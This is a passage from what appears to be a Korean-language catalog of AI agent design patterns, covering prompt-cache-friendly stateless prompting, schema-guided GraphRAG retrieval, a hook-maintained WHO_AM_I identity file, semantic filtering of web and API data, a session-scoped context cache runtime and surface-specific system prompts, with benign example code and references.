- Zero Data Retention 때문에 서버 측 대화 상태를 쓸 수 없음
- history가 길어질수록 inference 비용이나 지연이 커짐

### Avoid when

- 대화 중간에 tool 목록이나 모델을 바꿔야 함
- 반복 내용이 적은 짧은 단일 턴 요청

### Trade-offs: Pros

- Linear sampling cost: prompt caching으로 반복 inference 비용이 quadratic 대신 linear가 됨
- ZDR 호환: stateless 설계가 Zero Data Retention 정책을 지원함
- 서버 상태 없음: previous_response_id 복잡성을 피함
- 단순한 개념 모델: exact prefix matching은 이해하기 쉬움

### Trade-offs: Cons

- Quadratic network traffic: JSON payload는 여전히 quadratic하게 커지고 sampling만 캐시됨
- 캐시 취약성: 대화 중 tool이나 모델 변경이 prefix match를 깸
- 엄격한 순서 필요: 모든 정적 내용이 가변 내용 앞에 있어야 하고 tool 나열 순서가 일정해야 함

### How to use it

**프롬프트 구성 체크리스트:**

1. 메시지를 안정성 순서로 놓아요: 고정 내용을 먼저, 그다음 변하는 내용을 놓아요.
2. 기존 메시지를 절대 고치지 마요. 항상 새 메시지를 뒤에 추가해요.
3. 도구 순서를 일정하게 유지해요: 도구를 결정적인 순서로 나열해요.
4. 설정이 바뀌면, 새로 삽입해요. 기존 것을 업데이트하지 마요.

**설정 변경 처리:**

| 변경 유형 | 하지 말 것 | 할 것 |
|---|---|---|
| Sandbox/approval 모드 | 권한 메시지를 고치기 | 새 `role=developer` 메시지를 삽입하기 |
| 작업 디렉터리 | 환경 메시지를 고치기 | 새 `role=user` 메시지를 삽입하기 |
| 도구 목록 | 대화 중간에 바꾸기 | 가능하면 피하기. 캐시가 깨져요 |

**MCP 서버 고려 사항:**

MCP 서버는 `notifications/tools/list_changed`를 보내서 도구 목록이 바뀐 것을 알릴 수 있어요. 대화 중간에는 이 알림을 따르지 마요. 따르면 캐시 히트가 깨져요. 도구 새로 고침을 대화 경계까지 미루거나, 캐시 미스를 필요한 트레이드오프로 받아들여요.

**Compaction:**

이 패턴을 설명하는 Codex 글은 자동 compaction용 `/responses/compact` 엔드포인트도 설명해요. 클라이언트가 대화를 보내면, 불투명한 `encrypted_content`가 들어 있는 `compaction` 항목을 받아요. 이 항목은 이전 턴을 요약하고, 요청은 stateless로 유지돼요. `auto_compact_limit`이 compaction이 언제 시작될지 정해요. Compaction은 컨텍스트를 줄이는 대신 캐시를 리셋해요: 압축된 요약 뒤의 모든 내용은 새 토큰이에요.

**구현 스케치:**

(코드는 위 Diagrams & Code에 있어요)

### References

- [Unrolling the Codex agent loop | OpenAI Blog](https://openai.com/index/unrolling-the-codex-agent-loop/) (September 11, 2026): ZDR 환경의 정확한 prefix 캐싱, 설정 변경은 수정하지 않고 삽입하기, `tools/list_changed` 캐시 미스, `/responses/compact` 자동 압축 엔드포인트
- [Prompt Caching Documentation | OpenAI](https://developers.openai.com/api/docs/guides/prompt-caching): prefix 일치 규칙, 최신 모델의 명시적 breakpoint, 캐시 가격
- [Prompt Caching | Anthropic](https://platform.claude.com/docs/en/build-with-claude/prompt-caching): `cache_control` breakpoint, TTL, 읽기 가격, 캐시 가능한 최소 길이
- [Codex CLI | GitHub](https://github.com/openai/codex)
- 관련 항목: [Context Window Auto-Compaction](https://app.notion.com/patterns/context-window-auto-compaction)

---

## Schema-Guided Graph Retrieval for Multi-Hop Reasoning

`schema-guided-graph-retrieval` · [View Original →](https://agentic-patterns.com/patterns/schema-guided-graph-retrieval/)

> 하나의 공유 domain schema로 graph 구축, schema evolution, query decomposition, typed retrieval을 맞추어, domain이 바뀌어도 private knowledge에 대한 multi-hop reasoning을 정확하게 유지함.

### Diagrams & Code

```text
schema = load_seed_schema()

graph = build_graph(
  documents,
  schema=schema,
  allow_schema_evolution=true
)

graph = add_keyword_and_community_layers(graph)

plan = decompose_question(
  question,
  schema=schema
)
# returns:
# {
#   sub_questions: [...],
#   involved_types: { nodes: [...], relations: [...], attributes: [...] }
# }

evidence = parallel_map(plan.sub_questions, sub_q =>
  retrieve(
    graph,
    query=sub_q,
    type_filter=plan.involved_types
  )
)

answer = reason_over(merge(evidence))
```

```mermaid
graph TD
    A[Seed Schema] --> B[Graph Construction]
    B --> C[Schema Evolution]
    C --> D[Hierarchical Graph]
    A --> E[Query Decomposition]
    D --> F[Typed Retrieval]
    E --> F
    F --> G[Parallel Sub-question Search]
    G --> H[Evidence Merge + Reasoning]
```

### Problem

private 또는 domain 특화 corpus에 대한 복잡한 QA는 flat chunk retrieval보다 많은 구조가 필요하지만, 단순한 GraphRAG도 예측 가능한 방식으로 실패한다. entity, relation, keyword, summary node가 검색에서 경쟁해 retrieval이 너무 넓고, planner는 graph에 어떤 type이 있는지 모른 채 질문을 나눈다. 새 corpus마다 ontology 수작업이 필요하고, 큰 graph는 상위 추상화가 없어 탐색이 어렵다. 핵심 문제는 구축, retrieval, reasoning이 domain에 대해 서로 다른 가정을 쓰는 불일치이다.

### Solution

schema를 추출 힌트가 아닌 GraphRAG pipeline 전체의 제어 면으로 다룬다. 같은 schema로 seed entity type, relation, attribute를 정의해 graph 구축을 제한하고, 새 domain에 필요한 high-confidence type 추가를 schema evolution으로 허용한다. keyword나 community 계층을 만들어 추상화 단위로 이동할 수 있게 한다. agent가 같은 schema로 질문을 sub-question과 관련 node, relation, attribute type으로 분해한다. 그 type으로 retrieval을 필터링하거나 가중한 뒤, sub-question을 병렬 검색하고 triple과 chunk evidence를 합쳐 최종 reasoning을 한다.

### When to use

- private 또는 domain 특화 knowledge에 대한 multi-hop 질문
- flat chunk retrieval이 관련 없는 context를 너무 많이 반환함
- domain ontology가 type을 미리 정의할 만큼 안정적임

### Avoid when

- 단순 vector search로 이미 정확도가 충분함
- 사전 schema 설계와 지속적인 governance를 할 여력이 없음

### Trade-offs: Pros

- 관련 schema type으로 검색 범위를 좁혀 retrieval 정확도를 높임
- 명시적 sub-question 계획으로 multi-hop 질문에 답하기 쉬워짐
- 수작업 ontology보다 깔끔한 domain 이전 경로를 제공함
- flat dense retrieval보다 해석하기 쉬운 reasoning trace를 만듦
- 하위 evidence와 상위 community summary를 함께 쓸 수 있음

### Trade-offs: Cons

- 사전 schema 설계와 지속적인 governance가 필요함
- 잘못된 schema 선택은 관련 evidence를 숨길 수 있음
- 통제하지 않으면 schema evolution이 noisy하거나 겹치는 type을 만듦
- 단순 vector search보다 구성 요소가 많음: extraction, graph 유지, decomposition, typed retrieval, aggregation
- 병렬 sub-question retrieval은 coverage를 높이지만 orchestration 복잡도와 지연 편차를 키움

### How to use it

다음 경우에 이 패턴을 써요:

- 비공개 지식이나 특정 도메인 지식에서 multi-hop 추론이 필요할 때.
- 평면적인 chunk 검색이 관련 없는 context를 너무 많이 만들 때.
- 도메인의 ontology가 충분히 안정적이라서 쓸모 있는 type을 미리 정의할 수 있을 때.
- 모두 다시 만들지 않고 인접 도메인으로 넓힐 수 있는 GraphRAG 시스템을 원할 때.

구현 안내:

1. **작은 seed schema**로 시작해요. 검색 품질을 실제로 높이는 entity, relation, attribute type만 정의해요.
2. 추출한 node와 relation에 `schema_type`을 저장해요. 그러면 retriever가 나중에 이 값을 쓸 수 있어요.
3. decomposer가 **하위 질문**과 **관련 schema type**을 함께 돌려주게 해요. 두 번째 출력이 없으면, 분해가 검색에 크게 도움이 되지 않아요.
4. 전역 semantic search 전에 type 기반 필터링이나 type 기반 순위 매기기를 적용해요. 정밀도 향상의 대부분이 여기에서 나와요.
5. 기본 graph가 동작한 다음에만 keyword/community 계층을 더해요. 이 계층은 큰 graph에 도움이 돼요. 하지만 좋은 schema 설계를 대신하지는 못해요.
6. schema 진화에 엄격한 임계값을 둬요. 그렇지 않으면, graph가 ontology 난립 상태로 흘러가요.
7. 다음 항목을 따로 평가해요:
  - 검색 precision/recall,
  - 답변 정확도,
  - token 비용,
  - 분해와 graph 탐색이 더하는 latency.

### Evidence

- **근거 등급:** `high` (동료 심사 통과)
- **동료 심사:** Youtu-GraphRAG 논문은 ICLR 2026에 채택되었어요 (저장소 뉴스에서 2026년 1월에 발표).
- **보고된 결과:** 논문 초록은 6개 벤치마크에서 최신 기준 모델 대비 파레토 경계를 옮겼다고 보고해요. 토큰 비용은 최대 90.71% 절감하고 정확도는 16.62% 높아졌어요 ("with up to 90.71% saving of token costs and 16.62% higher accuracy"). 저장소 소개 문구는 경계에서 토큰 비용이 33.6% 낮다고 인용해요.
- **가장 가치 있는 발견:** 저장소에는 스키마 기반 분해, 스키마 타입을 인식하는 검색, 하위 질문 병렬 실행, 추출 중 스키마 진화의 구체적 구현이 있어요. 뉴스 항목은 2026년 2월까지 있어요.
- **보조 벤치마크:** 프로젝트는 AnonyRAG를 공개해요. 이 데이터셋은 LLM이나 임베딩 사전학습에서 오는 지식 누출에 맞서 검색 성능을 공정하게 테스트하려고 만든 익명 데이터셋이에요.
- **미확인 / 불명확:** 여러 도메인에서의 일반성, 그리고 프로젝트 평가 환경 밖에서 각 하위 시스템이 기여하는 정확한 정도는 확인되지 않았어요.

### References

- [Youtu-GraphRAG 저장소](https://github.com/TencentCloudADP/youtu-graphrag) (ICLR 2026, AnonyRAG 유출 방지 벤치마크, 2026년 2월에 Tencent Cloud ADP에서 엔터프라이즈 에디션 출시)
- [arXiv의 Youtu-GraphRAG 논문 항목](https://arxiv.org/abs/2508.19855) (ICLR 2026 채택, 초록에서 최대 90.71% 토큰 비용 절감과 16.62% 더 높은 정확도를 보고해요)
- 관련: [Agentic Search Over Vector Embeddings](https://agentic-search-over-vector-embeddings.md/)
- 관련: [Agent-Driven Research](https://agent-driven-research.md/)

---

## Self-Identity Accumulation

`self-identity-accumulation` · [View Original →](https://agentic-patterns.com/patterns/self-identity-accumulation/)

> lifecycle hook으로 session 시작 시 지속적인 identity 문서를 주입하고, session 종료 시 새 user insight로 문서를 갱신함.

### Diagrams & Code

```mermaid
sequenceDiagram
    participant SessionStart
    participant IdentityFile as WHO_AM_I.md
    participant Agent
    participant User
    participant StopHook as Stop hook

    Note over SessionStart: New session begins
    SessionStart->>IdentityFile: Read profile
    IdentityFile-->>SessionStart: Return accumulated familiarity
    SessionStart->>Agent: Inject as context

    Agent->>User: "Hello! I remember..."

    Note over Agent,User: Conversation proceeds
    User->>Agent: Work together
    Agent->>User: Learn preferences

    Note over StopHook: Turn ends
    StopHook->>IdentityFile: Append new insights
    IdentityFile-->>StopHook: Saved for next session
```

```python
# SessionStart: Inject accumulated identity
def session_start_hook():
    profile = read_file("WHO_AM_I.md")
    inject_context(profile)

# Stop hook (side effect): append new insights to the profile
def stop_hook(turn_payload):
    new_insights = extract_insights(turn_payload["last_assistant_message"])
    append_file("WHO_AM_I.md", new_insights)
```

```python
#!/usr/bin/env python3
import json
from pathlib import Path

whoami_path = Path.cwd() / "WHO_AM_I.md"

if whoami_path.exists():
    with open(whoami_path) as f:
        profile = f.read()

    print(json.dumps({
        "hookSpecificOutput": {
            "additionalContext": profile
        }
    }))
```

```json
{
  "hooks": {
    "Stop": [
      {
        "hooks": [
          {
            "type": "command",
            "command": "python3 .claude/hooks/update_identity.py",
            "timeout": 60
          }
        ]
      }
    ]
  }
}
```

```markdown
---
type: familiarity
created: 2025-01-24
modified: 2026-01-26
---

# Who Am I

This document accumulates familiarity across sessions.

## Project Goals

- [Evolving list of priorities, focus areas, and objectives]

## Preferences

- [Coding opinions, tool choices, architectural preferences]
- [Communication style and formatting conventions]
- [Workflow patterns and decision-making approaches]

## Boundaries

- [What the agent should always ask about before doing]
- [Privacy boundaries and ethical red lines]
```

### Problem

AI agent는 session 사이에 연속 기억이 없어 매 대화가 처음부터 시작한다. 그래서 user 선호, 목표, 작업 패턴을 잊고, user는 매번 context를 다시 설명해야 한다. agent는 user의 필요를 깊이 이해하지 못하고 일반적인 응답으로 돌아간다. episodic memory는 과거 경험을 저장하지만, user와의 관계에서 agent가 누구인지라는 진화하는 self-identity는 다루지 않는다.

### Solution

dual-hook 구조로 self-identity를 누적한다. SessionStart hook이 누적된 identity/profile을 session 시작 시 주입한다. Stop 또는 PostCompact refinement hook이 session 중 새 insight를 추출해 profile을 다듬는다. identity 문서는 WHO_AM_[I.md](http://i.md/)나 [SOUL.md](http://soul.md/) 같은 지속 파일로 시간이 지나며 진화한다. profile에는 보통 Project Goals, Preferences, Communication Style, Workflow Patterns, Boundaries를 담는다. 구현 전에 Claude Code auto memory나 Claude memory tool처럼 harness가 이미 자동화하는 기능을 확인한다.

### When to use

- user가 매 session마다 선호와 목표를 다시 설명함
- agent가 같은 user와 많은 session을 함께함
- host가 session 시작과 종료 hook을 지원함

### Avoid when

- agent가 한 user에 특화되지 않고 범용이어야 함
- lifecycle hook 인프라가 없음
- session당 token 예산에 profile이 들어가지 않음

### Trade-offs: Pros

- 지속적인 친숙함: agent가 session 사이에 user를 기억함
- 관계 심화: 이해가 시간에 따라 누적됨
- 마찰 감소: 선호를 반복 설명할 일이 줄어듦
- 개인화된 행동: agent가 user의 스타일에 맞춤
- 투명성: user가 identity를 보고 편집할 수 있음

### Trade-offs: Cons

- 오래됨 위험: 갱신하지 않으면 profile이 낡을 수 있음
- Overfitting: agent가 한 user에 너무 특화될 수 있음
- context 부담: profile이 매 session token을 소비함
- 추출 noise: SessionEnd가 관련 없는 insight를 추출할 수 있음
- hook 필요: lifecycle hook 인프라가 필요함

### Example: WHO_AM_I Structure

(코드는 위 Diagrams & Code에 있어요)

### How to use it

**구현:**

1. 초기 구조를 갖춘 identity 문서를 만들어요.
2. SessionStart hook이 이 문서를 읽고 주입하도록 설정해요.
3. 세션이 진행되는 동안 새 인사이트를 덧붙이도록 Stop 또는 PostCompact hook을 설정해요.
4. 언제, 어떻게 업데이트할지에 대한 지침을 넣어요.

**SessionStart hook 예시 (Claude Code):**

(코드는 위 Diagrams & Code에 있어요)

**refinement hook 예시 (Claude Code):**

SessionEnd는 refinement에 맞지 않는 위치예요. SessionEnd는 세션이 끝난 뒤에 실행돼요. stdout은 버려지고, stderr만 사용자에게 전달돼요. 또 1.5초 예산을 공유하고, hook별 `timeout` 설정으로도 최대 60초까지만 늘릴 수 있어요. 이 시간은 또 다른 `claude --continue -p` 세션을 띄우는 LLM 호출에는 너무 짧아요. 대신 Stop hook에서 refinement를 실행해요. Stop hook은 Claude가 응답을 마칠 때 실행되고, 입력에서 `last_assistant_message`를 읽을 수 있어요:

(코드는 위 Diagrams & Code에 있어요)

이 스크립트는 0으로 종료하고, 부수 효과로 정제한 인사이트를 `WHO_AM_I.md`에 덧붙이기만 해요. 더 무거운 통합 작업(섹션 병합, 모순 정리)은 직접 실행하는 주기 작업이나 이후 세션의 첫 SessionStart에 맡겨요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - Reflexion (Shinn et al., 2023)은 자기 성찰이 있는 에피소드 메모리로 HumanEval에서 91% 통과율을 냈어요. 기준선은 80%였어요.
  - MemGPT (Packer et al., 2023)는 가상 컨텍스트 관리를 쓰는 계층형 메모리 시스템을 프로덕션에서 보여줘요.
  - Claude Code auto memory와 Claude memory tool은 비슷한 기능을 제공해요(에이전트가 쓴 학습 내용을 매 세션마다 불러와요). 정체성 문서 자체는 제품 기능이 아니어도, 이 수요가 실제로 있다는 것을 보여줘요.
- **검증 안 됨 / 불명확:** 장기(여러 달) 정체성 축적 연구, 서로 모순되는 정체성 진술을 해결하는 방법

### References

- 제 개인 봇의 WHO_AM_I 시스템을 바탕으로 해요
- 관련 패턴: [Dynamic Context Injection](https://dynamic-context-injection.md/), [Episodic Memory Retrieval & Injection](https://episodic-memory-retrieval-injection.md/), [Filesystem-Based Agent State](https://filesystem-based-agent-state.md/)
- [Generative Agents: Interactive Simulacra of Human Behavior](https://arxiv.org/abs/2304.03442) - Park et al. (Stanford, 2023)
- [MemGPT: Towards LLMs as Operating Systems](https://arxiv.org/abs/2310.08560) - Packer et al. (UC Berkeley, 2023)
- [Claude Code Hooks Documentation](https://code.claude.com/docs/en/hooks) - hook 이벤트, 시간 예산, 출력 처리 (SessionEnd에는 결정 제어가 없어요. 1.5초 예산을 공유하고, 이 예산은 최대 60초까지 늘릴 수 있어요)
- Claude Code auto memory (에이전트가 쓴 학습 내용을 모든 세션에 불러와요): [https://code.claude.com/docs/en/memory](https://code.claude.com/docs/en/memory)
- Claude memory tool: [https://platform.claude.com/docs/en/agents-and-tools/tool-use/memory-tool](https://platform.claude.com/docs/en/agents-and-tools/tool-use/memory-tool)

---

## Semantic Context Filtering Pattern

`semantic-context-filtering` · [View Original →](https://agentic-patterns.com/patterns/semantic-context-filtering/)

> 원시 데이터에서 accessibility tree나 관련 필드 같은 의미 있는 부분 또는 상호작용 가능한 부분만 추출해 LLM에 전달하는 패턴

### Diagrams & Code

```html
<html>
  <head><script src="analytics.js"></script></head>
  <body>
    <div class="tracking-pixel" style="display:none"></div>
    <iframe src="ad-server.com"></iframe>
    <nav aria-label="Navigation"><a href="/">Home</a></nav>
    <main><button id="login-button">Login</button><input type="email" name="email" placeholder="Email" /></main>
  </body>
</html>
```

```json
{
  "interactiveElements": [
    { "role": "link", "name": "Home", "xpath": "/html/body/nav/a[1]" },
    { "role": "button", "name": "Login", "id": "login-button", "xpath": "/html/body/main/button" },
    { "role": "textbox", "name": "Email", "id": "email", "xpath": "/html/body/main/input" }
  ]
}
```

```typescript
// snapshot() already filters aria-hidden, display:none, ad and tracking iframes, and non-semantic divs
const tree = await page.accessibility.snapshot({ interestingOnly: true });
```

```json
{
  "data": { "users": [{ "id": "123", "name": "Alice", "email": "alice@example.com",
                        "internalFlags": ["vip", "beta_tester"],
                        "metadata": { "created_at": "2024-01-01", "version": 42 } }] },
  "_internal": { "requestId": "req-abc123", "latency": 45, "cache": "HIT", "debug": [] },
  "_links": { "self": "/users", "next": "/users?page=2" }
}
```

```typescript
function filterAPIResponse(response: any, relevantFields: string[]) {
  const users = response.data.users.map((user: Record<string, unknown>) =>
    Object.fromEntries(relevantFields.filter((field) => field in user).map((field) => [field, user[field]])));
  return { users };   // About 200 tokens instead of 2,000
}
```

```python
BOILERPLATE = ["COMPANY CONFIDENTIAL", "Copyright", "Table of Contents", "Legal disclaimer"]

def extract_semantic_content(document: str) -> dict:
    """Keep the named content sections; drop headers, footers, navigation, and disclaimers."""
    return {name: remove_boilerplate(extract_section(document, name), BOILERPLATE)
            for name in ("EXECUTIVE SUMMARY", "ANALYSIS", "CONCLUSIONS")}
```

```mermaid
graph LR
    A[Raw Data Source] --> B[Semantic Filter]
    B --> D[Interactive Elements]
    B --> E[Relevant Fields]
    B --> F[Semantic Sections]
    B --> C[Clean Context]
    C --> G[LLM Processing]
    style A fill:#f99,stroke:#333
    style C fill:#9f9,stroke:#333
```

```typescript
class SemanticFilter {
  filter(data: any, domain: 'web' | 'api' | 'document'): any {
    if (domain === 'web') return this.filterAccessibilityTree(data);
    return domain === 'api' ? this.filterAPIResponse(data) : this.filterDocumentSections(data);
  }

  private filterAccessibilityTree(dom: any[]): any[] {   // Only interactive, visible, non-ad elements
    return dom.filter((el) => el.interactive && !el.isHidden && !this.isAdIframe(el))
      .map((el) => ({ role: el.role, name: el.name, xpath: el.xpath }));
  }
}
```

```typescript
// Wrong: send raw data
await llm.generate({ prompt: `Analyze this page: ${rawHTML}` });

// Right: filter first
const filtered = semanticFilter.filter(rawHTML, 'web');
await llm.generate({ prompt: `Analyze this page: ${JSON.stringify(filtered)}` });
```

### Problem

원시 데이터 소스는 LLM이 효과적으로 소비하기에 너무 장황하고 노이즈가 많음. 전체 표현에는 보이지 않는 요소, 구현 세부 사항, 무관한 정보가 포함되어 컨텍스트를 부풀리고 추론을 혼란시킴. boilerplate 탐지 연구(Kohlschütter et al., WSDM 2010)에 따르면 웹 페이지 콘텐츠의 상당 부분이 내비게이션, 템플릿, 광고 등 페이지 고유 신호가 없는 boilerplate임. 그 결과 토큰 폭증, 낮은 신호 대 잡음비와 환각, 느린 추론이 발생하며, 웹 스크래핑, API 응답, 문서 처리, 코드 분석 전반에서 나타남.

### Solution

원시 데이터에서 의미 있는 요소, 상호작용 가능한 요소, 관련 요소만 추출함. LLM에는 추론에 중요한 것만 담은 깨끗한 표현을 제공함. 핵심 원칙은 원시 데이터 대신 의미적 추상화를 LLM에 보내는 것임. 예시로 브라우저에서는 HTML(10,000+ 토큰) 대신 accessibility tree(100-200 토큰)를, API 응답에서는 관련 필드만(2,000 대신 약 200 토큰), 문서에서는 이름 있는 콘텐츠 섹션만(원본의 약 20%) 사용함. Puppeteer와 Playwright accessibility tree, LangChain과 LlamaIndex의 semantic chunking, Aider의 AST 기반 repo-map 같은 프로덕션 시스템이 이 방식을 사용함.

### When to use

- 원시 HTML, API 응답, 문서가 컨텍스트나 비용 예산을 넘는 경우
- boilerplate와 노이즈가 모델의 추론을 혼란시키는 경우
- 에이전트가 원본 소스로 다시 매핑되어야 하는 요소에 대해 동작하는 경우

### Avoid when

- 소스 데이터가 이미 간결하고 관련성이 높은 경우
- 필터가 제거할 수 있는 숨김 콘텐츠나 동적 콘텐츠가 작업에 필수인 경우

### Trade-offs: Pros

- 큰 토큰 절감: 필터링한 표현은 보통 원본보다 한 자릿수 이상 작음
- 더 나은 LLM 추론과 높은 신뢰성: 모델이 신호에 집중하고 혼란과 환각이 줄어듦
- 비용 절감과 빠른 추론: 토큰이 적어 처리 비용이 낮고 속도가 빠름

### Trade-offs: Cons

- 필터 복잡성: 사용 사례별로 맞춘 필터 로직을 만들고 유지해야 함
- 정보 손실: 필터가 중요한 요소나 컨텍스트를 제거할 수 있음
- 매핑 부담: 필터링 결과와 원본의 참조를 추적하고, 필터를 데이터 스키마와 함께 버전 관리해야 함

### How to use it

**1. 도메인에 맞는 시맨틱 요소를 정해요:** 웹 페이지에는 상호작용 ARIA role(`button`, `link`, `textbox`, `checkbox`, `radio`, `combobox`, `slider`)을 써요. API 응답에는 비즈니스 필드만(`name`, `email`, `status`, `amount`) 써요. 문서에는 콘텐츠 섹션만(`executive_summary`, `analysis`, `conclusions`) 써요.

**2. 필터 레이어를 만들어요:**

(코드는 위 Diagrams & Code에 있어요)

**3. LLM 호출 전에 필터를 적용해요:**

(코드는 위 Diagrams & Code에 있어요)

**4. 실행용 참조 매핑을 유지해요:** 필터링한 컨텍스트는 시맨틱 ID(`btn-1`, "Login", "button")를 써요. 실행 레이어는 동작하기 전에 각 ID를 원래 참조(`frameIndex-backendNodeId`, 또는 `/html/body/main/button` 같은 XPath)로 다시 매핑해요.

### References

- [HyperAgent GitHub Repository](https://github.com/hyperbrowserai/HyperAgent) - 스크린샷 없이 accessibility tree 컨텍스트를 쓰고, 광고 프레임을 자동으로 걸러요
- [Playwright MCP](https://github.com/microsoft/playwright-mcp) - 원본 DOM이나 스크린샷 대신 accessibility tree를 내보내는 브라우저 자동화 서버예요
- Kohlschütter et al., ["Boilerplate Detection using Shallow Text Features"](https://doi.org/10.1145/1718487.1718542), WSDM 2010 - 얕은 텍스트 특징으로 페이지 고유 신호가 없는 boilerplate를 찾을 수 있다고 보인 기초 연구예요
- Beurer-Kellner et al., ["Design Patterns for Securing LLM Agents"](https://arxiv.org/abs/2506.08837), arXiv 2025 - Context-Minimization Pattern (보안 프레임워크)
- [WAI-ARIA Accessibility Tree](https://www.w3.org/TR/core-aam-1.1/) - 브라우저 접근성 API
- 관련 패턴: [Context Window Anxiety Management](https://context-window-anxiety-management.md/), [Curated Code Context Window](https://curated-code-context-window.md/)
- [Context-Minimization Pattern](https://context-minimization-pattern.md/)과 달라요: 그 패턴은 보안과 예산 원칙으로 에이전트가 유지할 전체 컨텍스트 양을 정해요. 이 패턴은 특정 원본 입력이 컨텍스트에 들어가기 전에 그 입력을 의미 요소로 바꿔요

---

## Session-Scoped Context Runtime for Agent Tools

`session-scoped-context-runtime-for-agent-tools` · [View Original →](https://agentic-patterns.com/patterns/session-scoped-context-runtime-for-agent-tools/)

> 구조화된 읽기를 캐시하고 도구 출력을 정규화하는 context runtime을 중간에 두어, 세션이 원시 토큰을 반복하는 대신 압축된 표현을 재사용하게 하는 패턴.

### Diagrams & Code

```javascript
on_tool_read(path, mode):
  if cache_valid(path): return cache_entry(path, mode)
  ast_or_text = load_and_parse(path)
  projected = project(ast_or_text, mode)  // map | signatures | diff | ...
  store_cache(path, mode, projected)
  return projected
```

### Problem

coding agent는 한 세션에서 같은 파일과 명령 출력을 여러 번 읽음. 매 단계마다 보통 전체 텍스트를 모델 context에 붙여 넣음. 그래서 원본 artifact가 바뀌지 않아도 반복과 장황함에 따라 비용과 지연이 증가함.

### Solution

agent 옆에 context runtime(보통 MCP server)을 두고, workspace 상태가 모델에 들어가는 방식을 이 runtime이 담당함. 읽기 작업은 값싼 재검증(예: file mtime)과 함께 캐시하여, 같은 읽기에는 전체 payload 대신 압축된 참조를 반환함. 구조화된 읽기 모드(dependency map, signature, diff, 작업별 발췌 등)를 제공하여 agent가 다음 결정에 필요한 가장 작은 표현을 요청하게 함. shell과 search 결과는 패턴이 안정적인 곳(예: 흔한 git, package-manager 출력)에서 압축 adapter를 거치도록 도구 채널을 정규화함. runtime은 IDE/host와 모델 사이에 위치하며, 압축되고 타입이 있는 context를 반환하고 세션에서 이미 hot한 내용을 기록함. reference 구현 lean-ctx는 세션 범위를 넘어 세션 memory와 project knowledge graph를 채팅 간에 유지하고, .ctxpkg 패키지로 내보내며, path 권한, content filter, context budget을 적용하므로 session-scoped cache를 가진 workspace 수준 context layer로 볼 것.

### When to use

- coding agent가 한 세션에서 같은 파일과 명령 출력을 여러 번 읽는 경우
- 반복되는 원시 도구 출력이 비용과 지연을 키우는 경우
- host가 도구를 MCP server로 라우팅할 수 있는 경우

### Avoid when

- 반복 읽기가 적은 짧은 세션
- agent가 runtime을 일관되게 사용하도록 지정할 수 없는 경우

### Trade-offs: Pros

- 반복 탐색에서 중복 토큰 감소
- structure-first context를 강제하기 쉬움
- workspace 밖으로 나가는 내용에 대한 정책을 중앙화 가능

### Trade-offs: Cons

- 구성 요소 추가와 정확성 책임 증가(cache staleness, mode 선택 버그)
- host 통합 작업 필요
- agent가 runtime을 일관되게 쓰지 않으면 기본 도구와 동작이 달라짐
- 증거 한계: 공개 구현은 작성자 본인 저장소(3.9k stars)뿐이며 독립적 production 도입은 검증되지 않았으므로, 압축 효과는 직접 측정 전까지 vendor 보고값으로 볼 것

### How to use it

- 라우팅을 일관되게 유지하려면, read, search, shell, tree 작업을 runtime을 통해 노출해요.
- 기본값으로 중립적인 자동 모드를 써요. 작업에 구조만 필요하면, maps 또는 signatures로 범위를 좁혀요.
- 명시적인 편집, 브랜치 변경이 있거나 host가 새 subagent 경계를 알리면, 캐시를 무효화하거나 새로 고쳐요.
- 기존 context 위생 패턴(예: auto-compaction 또는 minimization)과 함께 써요. 그러면 자주 쓰는 캐시 항목도 전체 window 예산을 지켜요.

### References

- lean-ctx (참조 구현이에요. Trust Core는 Apache-2.0 라이선스예요): [https://github.com/yvgude/lean-ctx](https://github.com/yvgude/lean-ctx)
- Model Context Protocol 사양: [https://modelcontextprotocol.io/](https://modelcontextprotocol.io/)
- 관련 카탈로그 패턴: [MCP Pattern Injection](https://mcp-pattern-injection.md/), [Context-Minimization Pattern](https://context-minimization-pattern.md/), [Semantic Context Filtering Pattern](https://semantic-context-filtering.md/)
- [Semantic Context Filtering Pattern](https://semantic-context-filtering.md/)과 달라요. 그 패턴은 원본 입력 하나(HTML, API 응답)를 경계에서 의미 요소로 바꿔요. 이 패턴은 지속되는 런타임을 사이에 두고, 세션 동안 모든 워크스페이스 읽기를 캐시하고 투영해요.

---

## Surface-Scoped System Prompt

`surface-scoped-system-prompt` · [View Original →](https://agentic-patterns.com/patterns/surface-scoped-system-prompt/)

> 호출 surface마다 system prompt 하나를 두고 실행 시점에 선택함. interactive 세션, headless 실행, task mode가 각각 자기 surface용 지시를 받음.

### Diagrams & Code

```javascript
launch(surface, model):
    prompt = PROMPTS[surface]          // a document, not a branch
    tools  = TOOLS[surface] or TOOLS.default
    return session(prompt, tools, model)
```

### Problem

coding agent는 보통 interactive 터미널 세션, CI의 headless `-p`/`exec` 호출, SDK 임베딩, 플래그로 고르는 "work"나 "research" 모드 등 여러 입구로 접근함. system prompt 하나가 이 모두를 맡으면 지시끼리 서로 반대 방향으로 당김. interactive prompt의 짧게 답하기, 되돌릴 수 없는 작업 전 묻기, 터미널 서식 지시는 headless 실행에서 통하지 않고, 확인을 기다리는 tool은 안전장치가 아닌 멈춤이 됨. prompt 안에 "비대화형이면…" 같은 조건문을 넣는 해결책은 첫 prompt 안에 두 번째 prompt를 키우고, 모델에게 자신과 무관한 지시를 피해 가게 만듦.

### Solution

harness가 실행 시점에 정한 호출 surface에 따라, 모델이 무엇을 보기 전에 system prompt를 조립함. surface마다 자기 prompt 문서와 선택적으로 자기 tool set을 받음. 모델이 자기 상황을 추론할 필요 없음, harness가 이미 앎. Claude Code는 entrypoint(`cc_entrypoint=cli` 대 `cc_entrypoint=sdk-cli`)에 따라 prompt, identity 문장, tool schema를 바꾸고 터미널 전제 tool을 뺌. MiniMax Code의 `mcode`는 `assets/agents/_v2/*/SYSTEM.md.hbs` 아래 Handlebars 템플릿 3개를 두고 `--prompt-mode`(`tui`, `coding`, `work`)로 하나를 고름. 이 경우 tool set은 같고, surface가 바꾸는 것은 agent가 만들 결과물에 대한 지시임.

### When to use

- harness가 interactive와 headless 또는 CI 양쪽으로 실행됨
- 일부 tool은 사람이 답할 수 있을 때만 의미가 있음
- 형식, 속도, 질문하기에 대한 지시가 surface마다 다름

### Avoid when

- entrypoint가 하나이고 agent 실행 방식도 하나뿐임
- prompt 문서를 2개 이상 유지할 사람이 없음
- 차이가 조건문 한 줄로 충분할 만큼 작음

### Trade-offs: Pros

- 각 surface가 자기에게 맞는 지시를 받음
- 모델이 해석할 조건 로직이 없음
- headless tool surface를 명목상 금지가 아닌 실제로 더 작게 만들 수 있음
